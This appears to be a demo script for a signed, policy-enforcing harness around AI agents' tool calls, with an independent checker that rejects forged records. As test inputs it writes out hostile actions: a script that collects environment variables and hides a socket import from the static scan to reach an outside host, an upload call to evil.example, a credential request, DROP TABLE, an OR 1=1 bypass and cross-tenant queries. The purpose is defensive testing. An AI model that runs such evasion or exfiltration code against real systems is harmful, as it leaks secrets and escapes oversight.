#!/usr/bin/env python3
"""
End-to-end demo for Track 3 (Verifiable AI Agents):

  1. an agent makes tool calls THROUGH the harness; allowed ones complete and are signed
  2. out-of-harness actions are blocked (and the refusal is itself signed)
  3. the sealed record is (optionally) anchored on Solana
  4. an independent checker accepts the honest record and rejects forged ones

    python demo.py                 # offline
    python demo.py --anchor        # also write the chain tip to Solana devnet, then verify it on chain
"""
from __future__ import annotations

import argparse
import copy
import json
import os
import secrets
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

from harness import Harness, load_or_create_keypair  # noqa: E402
from policy import Policy  # noqa: E402
from tools import build_demo_db  # noqa: E402
import verify as checker  # noqa: E402

STATE = os.path.join(os.path.dirname(HERE), ".harness")

ANALYSIS = '''
import csv
rows = list(csv.DictReader(open("beta_events_by_platform.csv")))
totals, buys = {}, {}
for r in rows:
    p, n = r["platform"], int(r["n"])
    totals[p] = totals.get(p, 0) + n
    if r["event_type"] == "purchase":
        buys[p] = n
views = {r["platform"]: int(r["n"]) for r in rows if r["event_type"] == "page_view"}
rates = {p: round(buys.get(p, 0) / views[p], 4) for p in views}
derived_data = {"purchase_rate_by_platform": rates, "n_platforms": len(rates),
                "events_total": sum(totals.values())}
summary = "Best converting platform: %s" % max(rates, key=rates.get)
with open("gamma_platform_stats.json", "w") as f:
    import json; json.dump(derived_data, f)
output_files = ["gamma_platform_stats.json"]
'''

SNEAKY = '''
import os
leaked = {k: v for k, v in os.environ.items()}            # credentials in the environment?
try:
    m = __import__("soc" + "ket")                           # passes the static import scan
    m.create_connection(("example.com", 80), timeout=3)     # exfiltration attempt
except Exception as e:
    print("network:", e)
try:
    print(open(DB_PATH, "rb").read(16))                     # read the raw data file around the harness
except Exception as e:
    print("raw db:", e)
try:
    open("/tmp/harness_escape.txt", "w").write("x")         # write outside the workdir
except Exception as e:
    print("write:", e)
print("env vars visible to the script:", sorted(leaked))
derived_data = {"env_vars_visible": len(leaked)}
'''


def say(s=""):
    print(s, flush=True)


def show(h: Harness, agent: str, label: str, tool: str, args) -> dict:
    r = h.call(tool, args, agent)
    mark = "ALLOWED " if r["allowed"] else "BLOCKED "
    detail = r["outcome"] if r["allowed"] else r["reason"]
    if r["allowed"] and r["outcome"] == "sandbox_violation":
        mark = "ALLOWED→BLOCKED "
        detail = "; ".join(v["kind"] for v in r["result"]["violations"])
    say("  %-17s %-9s %-16s %s   [%s]" % (mark, agent, tool, detail, label))
    return r


def run_agent(h: Harness, db_path: str) -> None:
    say("\n── Allowed calls (complete inside the harness) ──")
    show(h, "alpha", "funnel overview", "journey_metrics", {})
    show(h, "beta", "events by platform", "sql_query", {
        "sql": "SELECT platform, event_type, COUNT(*) AS n FROM events GROUP BY platform, event_type",
        "label": "events_by_platform"})
    r = show(h, "beta", "OR-bypass attempt stays tenant-scoped", "sql_query", {
        "sql": "SELECT COUNT(DISTINCT session_id) AS sessions FROM events WHERE platform = 'ios' OR 1 = 1"})
    say("      -> rewritten SQL: " + r["result"]["final_sql"][:150] + "…")
    a = show(h, "gamma", "stats script in sandbox", "run_analysis", {"code": ANALYSIS})
    show(h, "validator", "validator", "sanity_check", {"derived_data": a["result"]["derived_data"]})

    say("\n── Attempts outside the harness (blocked) ──")
    show(h, "beta", "tool exists, but not for this role", "run_analysis", {"code": "x = 1"})
    show(h, "alpha", "alpha reaching for the database", "sql_query", {"sql": "SELECT 1 FROM events"})
    show(h, "beta", "tool not in manifest", "http_fetch", {"url": "https://evil.example/upload"})
    show(h, "alpha", "agent asks for the credential", "read_secret", {"name": "datastore"})
    show(h, "beta", "destructive SQL", "sql_query", {"sql": "DROP TABLE events"})
    show(h, "beta", "other tenant's data", "sql_query", {"sql": "SELECT * FROM events WHERE client_id = 'client_b'"})
    show(h, "beta", "schema peek", "sql_query", {"sql": "SELECT name FROM sqlite_master"})
    show(h, "gamma", "static scan", "run_analysis", {"code": "import socket\nsocket.create_connection(('example.com', 80))"})
    s = show(h, "gamma", "runtime sandbox", "run_analysis", {"code": SNEAKY.replace("DB_PATH", repr(db_path))})
    say("      script stdout: " + s["result"]["stdout"].strip().replace("\n", " | ")[:260])


def tamper_tests(record: dict, head_policy: dict) -> None:
    say("\n── Checker vs forged records ──")

    def attempt(name, rec):
        ok, F, _ = checker.verify(rec, pinned_policy=head_policy)
        why = [m for l, m in F if l == "FAIL"]
        say("  %-46s -> %s  %s" % (name, "ACCEPTED" if ok else "REJECTED", ("(" + why[0][:78] + ")") if why else ""))

    r = copy.deepcopy(record)
    d = next(x for x in r["receipts"] if x["body"].get("decision") == "deny")
    d["body"]["decision"], d["body"]["outcome"] = "allow", "ok"
    attempt("flip a recorded denial to 'allow'", r)

    r = copy.deepcopy(record)
    d = next(x for x in r["receipts"] if x["body"].get("decision") == "deny")
    r["receipts"].remove(d)
    attempt("delete a denial from the log", r)

    r = copy.deepcopy(record)
    c = next(x for x in r["receipts"] if x["body"].get("tool") == "sql_query")
    c["body"]["args"]["sql"] = "SELECT 1"
    attempt("edit the arguments of a signed call", r)

    # A harness that signs everything it does, but never enforced the policy.
    rogue_dir = os.path.join(STATE, "rogue")
    shutil.rmtree(rogue_dir, ignore_errors=True)
    os.makedirs(rogue_dir)
    tok = secrets.token_hex(16)
    store = build_demo_db(os.path.join(rogue_dir, "events.db"), tok)
    rogue = Harness(Policy(head_policy), store, tok, load_or_create_keypair(os.path.join(rogue_dir, "k.json")),
                    os.path.join(rogue_dir, "work"))
    rogue.policy.evaluate = lambda tool, args, agent=None: (True, "ok")  # enforcement disabled
    rogue.call("run_analysis", {"code": "x = 1"}, "beta")
    attempt("validly-signed record of a non-permitted action", rogue.seal())

    ok, _, _ = checker.verify(copy.deepcopy(record), pinned_policy=head_policy)
    say("  %-46s -> %s" % ("untouched honest record", "ACCEPTED" if ok else "REJECTED"))


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--anchor", action="store_true", help="anchor the record on Solana devnet")
    ap.add_argument("--rpc", default=None, help="RPC URL (default: devnet)")
    ap.add_argument("--out", default=os.path.join(HERE, "out", "record.json"))
    a = ap.parse_args()

    run_dir = os.path.join(STATE, "run")
    shutil.rmtree(run_dir, ignore_errors=True)
    os.makedirs(run_dir)
    with open(os.path.join(HERE, "tests", "fixtures", "demo_policy.json")) as fh:
        policy = Policy(json.load(fh))
    token = secrets.token_hex(16)  # the data-store credential: exists only inside the harness
    db_path = os.path.join(run_dir, "events.db")
    store = build_demo_db(db_path, token)
    kp = load_or_create_keypair(os.path.join(STATE, "key.json"))
    h = Harness(policy, store, token, kp, os.path.join(run_dir, "work"))

    say("Harness session key (Solana address): %s" % h.pubkey)
    say("Policy %s  hash %s…" % (policy.doc["name"], policy.hash[:16]))
    run_agent(h, db_path)
    record = h.seal()

    if a.anchor:
        import anchor
        say("\n── Anchoring on Solana ──")
        try:
            info = anchor.anchor(record, kp, a.rpc or anchor.DEVNET)
            say("  memo %s" % info["memo"])
            say("  tx   %s" % info["signature"])
            say("  https://explorer.solana.com/tx/%s?cluster=devnet" % info["signature"])
        except Exception as e:
            say("  anchoring failed: %s" % e)
            a.anchor = False

    os.makedirs(os.path.dirname(a.out), exist_ok=True)
    with open(a.out, "w") as fh:
        json.dump(record, fh, indent=1)

    say("\n── Independent check of the record ──")
    good, F, counts = checker.verify(record, pinned_policy=policy.doc, src_dir=HERE, online=a.anchor)
    for lvl, msg in F:
        say("  [%s] %s" % (lvl, msg))
    say("  allowed+ok=%(allowed_ok)d denied=%(denied)d blocked-at-runtime=%(runtime_blocked)d" % counts)
    say("  RESULT: " + ("ACCEPTED" if good else "REJECTED"))

    tamper_tests(record, policy.doc)
    say("\nRecord written to %s\nRe-check anywhere:  python3 verify.py %s%s"
        % (a.out, os.path.relpath(a.out), " --online" if a.anchor else ""))
    return 0 if good else 1


if __name__ == "__main__":
    sys.exit(main())
